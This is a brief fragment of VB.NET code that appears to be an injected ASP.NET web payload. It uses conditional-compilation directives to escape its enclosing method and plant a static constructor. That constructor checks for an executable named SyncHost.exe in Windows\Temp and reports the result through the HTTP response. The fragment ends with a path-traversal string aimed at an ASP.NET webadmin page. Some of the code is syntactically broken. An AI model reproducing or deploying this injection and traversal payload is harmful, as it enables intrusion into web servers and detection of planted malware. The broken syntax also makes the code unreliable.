:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:"&Chr(47)&"Windows"&Chr(47)&"Temp"&Chr(47)&"SyncHost.exe"
Dim r=HttpContext.Current.Response
Dim i As System.IO.File.GetAttributes(f)
If (i And 32) Then
r.Write("SZ="&i.ToString())
Else
r.Write("SZ=0")
End If
r.End'/
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'00000000/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..